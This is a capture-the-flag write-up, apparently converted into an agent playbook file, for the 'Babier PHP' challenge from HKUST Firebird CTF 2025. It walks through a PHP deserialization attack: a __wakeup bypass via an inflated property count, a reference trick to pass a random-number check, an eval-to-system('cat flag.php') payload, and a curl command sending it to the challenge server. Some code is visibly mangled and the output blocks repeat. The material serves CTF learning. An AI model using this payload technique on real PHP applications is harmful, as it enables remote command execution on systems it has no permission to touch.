---
id: challenge-babier-php-594b24
name: Babier PHP
description: Solved by: @siunam 4 solves / 894 points Author: @ppcc Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆☆
category: web
triggers: [babier php, deserialization, hkust firebird ctf competition 2025, babier, php]
tools: [curl]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-4015ed3b16d5
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Babier PHP

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-4015ed3b16d5.json` (`TECH-B5FC4A45C322E467`)
**Source validation:** `imported`

## When to use

- Babier PHP
- deserialization
- HKUST Firebird CTF Competition 2025

## Steps

### 1. Enumeration

Same as the last part, Baby PHP. Highly recommend you to read the [last part's writeup]() if you haven't done so. This time, other classes except A are different. Let's take a look at the modified class B: In magic method call, although the for loop check is a little bit different, the bypass method is exactly the same. However, magic method wakeup is causing us some troubles. According to its documentation, it said: Conversely, unserialize() checks for the presence of a function with the magic

```bash
class B
{
    public $command;
    public $guess;
    public $random_number;
    public function __wakeup()
    {
        $this->command = "echo 'flag';";
    }

    public function __call($method, $args)
    {
        // You will get it eventually after the competition. 
        for ($i = 0; $i guess = random_int(0, getrandmax());
            if ($this->guess !== $this->random_number) {
                // echo "Incorrect guess: " . $this->guess . ""; // Also no more leaked random number
                return;
            }
        }
        eval($this->command);
    }
}
```

### 2. Exploitation

To bypass magic method wakeup, we need to first get our normal serialized payload: payload.php Then, we modify "A":1's 1 to be greater than 1: Flag: <REDACTED_FLAG>

```bash
class = new B();
$a->class->command = "system('cat flag.php');";
$a->class->guess = 1;
$a->class->random_number = &$a->class->guess;

$serialized = serialize($a);
echo $serialized;
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Babier-PHP)-[2025.01.13|17:53:15(HKT)] └> php payload.php O:1:"A":1:{s:5:"class";O:1:"B":3:{s:7:"command";s:23:"system('cat flag.php');";s:5:"guess";i:1;s:13:"random_number";R:4;}} [...]

### 3. Exploitation (command 2)

To bypass magic method wakeup, we need to first get our normal serialized payload: payload.php Then, we modify "A":1's 1 to be greater than 1: Flag: <REDACTED_FLAG>

```bash
O:1:"A":1337:{s:5:"class";O:1:"B":3:{s:7:"command";s:23:"system('cat flag.php');";s:5:"guess";i:1;s:13:"random_number";R:4;}}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Babier-PHP)-[2025.01.13|17:53:15(HKT)] └> php payload.php O:1:"A":1:{s:5:"class";O:1:"B":3:{s:7:"command";s:23:"system('cat flag.php');";s:5:"guess";i:1;s:13:"random_number";R:4;}} [...]

### 4. Exploitation (command 3)

To bypass magic method wakeup, we need to first get our normal serialized payload: payload.php Then, we modify "A":1's 1 to be greater than 1: Flag: <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Babier-PHP)-[2025.01.13|17:54:46(HKT)]
└> curl --get http://phoenix-chal.firebird.sh:36011/ --data-urlencode "payload=O:1:\"A\":2:{s:5:\"class\";O:1:\"B\":3:{s:7:\"command\";s:23:\"system('cat flag.php');\";s:5:\"guess\";i:1;s:13:\"random_number\";R:4;}}"
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Babier-PHP)-[2025.01.13|17:53:15(HKT)] └> php payload.php O:1:"A":1:{s:5:"class";O:1:"B":3:{s:7:"command";s:23:"system('cat flag.php');";s:5:"guess";i:1;s:13:"random_number";R:4;}} [...]

## Placeholders to review

`HKUST`, `PHP`, `HKT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
